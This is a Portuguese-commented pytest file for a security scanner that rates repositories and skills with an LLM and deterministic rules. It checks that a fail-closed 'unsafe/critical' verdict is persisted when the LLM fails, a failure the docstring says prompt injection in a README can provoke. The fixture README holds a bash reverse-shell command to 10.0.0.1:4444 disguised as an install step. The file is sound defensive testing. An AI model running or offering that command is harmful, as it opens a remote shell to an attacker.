"""Etapa 2 (llm-analyzer#0) — o veredito fail-closed era descartado pelos runners.

BUG: quando o LLM falha (Ollama fora, timeout, resposta em prosa — provocável por
prompt injection no README) e a varredura determinística acha HIGH/CRITICAL,
`_aplicar_seguranca_deterministica` promovia o resultado a success=True com o
veredito Não/Crítico, mas MANTINHA a chave 'error' herdada de
`_call_ollama_with_escalation`/`_call_ollama`. Todos os runners do app.py (e o
routers/skills.py) checam `"error" in result` ANTES de persistir: o veredito
fail-closed era jogado fora e, na reavaliação (update_all_runner), o repo seguia
com o antigo seguro='Sim'/nivel_risco='Baixo' mesmo com reverse shell no README.

FIX: no ramo fail-closed a chave 'error' sai do resultado (o motivo original é
preservado em 'llm_error' para diagnóstico). Sem achado HIGH/CRITICAL o erro do
LLM continua sendo erro (nada a salvar).

Air-gapped: as chamadas de LLM são dubladas; o banco é um SQLite em tmp_path.
"""
from __future__ import annotations

from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

from backend import llm_analyzer as A
from backend import security_rules as R

README_REVERSE_SHELL = (
    "# Ferramenta util\n\nInstalacao rapida:\n\n"
    "    bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
)
# Formato REAL de falha de _call_ollama_with_escalation (llm_analyzer.py).
FALHA_ESCALATION = {"error": "Todos os 1 providers falharam.", "_models_tried": ["m"]}
# Formato REAL de falha de _call_ollama.
FALHA_CALL_OLLAMA = {"error": "Erro ao processar com o LLM após 3 tentativas: JSON invalido"}


def _findings_critical() -> list[dict]:
    findings = R.scan_content(README_REVERSE_SHELL)["findings"]
    assert any(f["regra"] == "REVERSE_SHELL" for f in findings)
    return findings


# ---------------------------------------------------------------------------
# Contrato da função pura
# ---------------------------------------------------------------------------

def test_fail_closed_remove_chave_error_do_resultado():
    res = A._aplicar_seguranca_deterministica(dict(FALHA_ESCALATION), _findings_critical(), "repo-x")
    assert res["success"] is True
    assert res["data"]["seguro"] == "Não"
    assert res.get("deterministic_only") is True
    # O contrato consumido pelos runners: sem 'error' → o veredito é persistido.
    assert "error" not in res


def test_fail_closed_preserva_motivo_do_llm_em_llm_error():
    res = A._aplicar_seguranca_deterministica(dict(FALHA_CALL_OLLAMA), _findings_critical(), "s")
    assert "error" not in res
    assert res.get("llm_error") == FALHA_CALL_OLLAMA["error"]


def test_falha_do_llm_sem_high_critical_continua_erro():
    """Controle: sem achado relevante não há veredito fail-closed — segue erro."""
    res = A._aplicar_seguranca_deterministica(dict(FALHA_ESCALATION), [], "repo-x")
    assert res.get("error") == FALHA_ESCALATION["error"]
    assert not res.get("success")
    assert "data" not in res


# ---------------------------------------------------------------------------
# analyze_repository / analyze_skill com o LLM falhando de verdade (dublado)
# ---------------------------------------------------------------------------

def test_analyze_repository_llm_falhou_entrega_veredito_sem_error(monkeypatch):
    monkeypatch.setattr(A, "_call_ollama_with_escalation", lambda *a, **k: dict(FALHA_ESCALATION))
    res = A.analyze_repository(
        {"name": "repo-mau", "readme": README_REVERSE_SHELL, "file_tree": []}, local_context="")
    assert "error" not in res
    assert res["success"] is True
    assert res["data"]["seguro"] == "Não"
    assert res["data"]["nivel_risco"] == "Crítico"


def test_analyze_skill_llm_falhou_entrega_veredito_sem_error(monkeypatch):
    monkeypatch.setattr(A, "_call_ollama", lambda *a, **k: dict(FALHA_CALL_OLLAMA))
    res = A.analyze_skill(
        {"nome": "skill-ma", "arquivo": "s.md", "conteudo": README_REVERSE_SHELL}, local_context="")
    assert "error" not in res
    assert res["data"]["seguro"] == "Não"


# ---------------------------------------------------------------------------
# Nível runner: o que o update_all_runner / analyze_file_runner GRAVAM no banco
# ---------------------------------------------------------------------------

def _iso_db(tmp_path, monkeypatch):
    import backend.database as db_module
    engine = create_engine(
        f"sqlite:///{tmp_path / 'failclosed.db'}", connect_args={"check_same_thread": False}
    )
    db_module.Base.metadata.create_all(bind=engine)
    TestSession = sessionmaker(bind=engine, autoflush=False, autocommit=False)
    monkeypatch.setattr(db_module, "SessionLocal", TestSession)
    return db_module, TestSession


def test_update_all_runner_substitui_veredito_seguro_antigo(tmp_path, monkeypatch):
    """Cenário do achado: repo salvo como seguro=Sim/Baixo; o README passa a ter
    reverse shell e o LLM responde prosa. A reavaliação tem de gravar Não/Crítico."""
    db_module, TS = _iso_db(tmp_path, monkeypatch)
    import backend.app as app
    from backend.state import active_tasks

    url = "https://github.com/acme/ferramenta"
    db = TS()
    db.add(db_module.RepositorioAnalisado(url=url, nome="ferramenta", seguro="Sim", nivel_risco="Baixo"))
    db.commit()
    db.close()

    monkeypatch.setattr(app, "read_local_context", lambda base_path=None: "")
    monkeypatch.setattr(app, "get_repo_details", lambda u: {
        "name": "ferramenta", "readme": README_REVERSE_SHELL, "file_tree": [], "stars": 1})
    monkeypatch.setattr(A, "_call_ollama_with_escalation", lambda *a, **k: dict(FALHA_ESCALATION))

    tid = "t-etapa2-failclosed-update-all"
    try:
        app.update_all_runner(tid, [url])
        assert active_tasks[tid]["repos"][url]["status"] == "completed"
    finally:
        active_tasks.pop(tid, None)

    db = TS()
    try:
        row = db.query(db_module.RepositorioAnalisado).filter_by(url=url).first()
        assert (row.seguro, row.nivel_risco) == ("Não", "Crítico")
    finally:
        db.close()


def test_analyze_file_runner_grava_skill_fail_closed(tmp_path, monkeypatch):
    """Mesmo buraco no caminho de skills (analyze_skill → analyze_file_runner)."""
    db_module, TS = _iso_db(tmp_path, monkeypatch)
    import backend.app as app
    from backend.state import active_tasks

    monkeypatch.setattr(app, "read_local_context", lambda base_path=None: "")
    monkeypatch.setattr(A, "_call_ollama", lambda *a, **k: dict(FALHA_CALL_OLLAMA))

    tid = "t-etapa2-failclosed-skill"
    try:
        app.analyze_file_runner(tid, "skills.md", [], [{"nome": "skill-ma", "conteudo": README_REVERSE_SHELL}])
        erros = (active_tasks[tid].get("result") or {}).get("errors", [])
        assert erros == []
    finally:
        active_tasks.pop(tid, None)

    db = TS()
    try:
        row = db.query(db_module.SkillAnalisada).filter_by(caminho="upload://skills.md/skill-ma").first()
        assert row is not None
        assert row.seguro == "Não"
    finally:
        db.close()
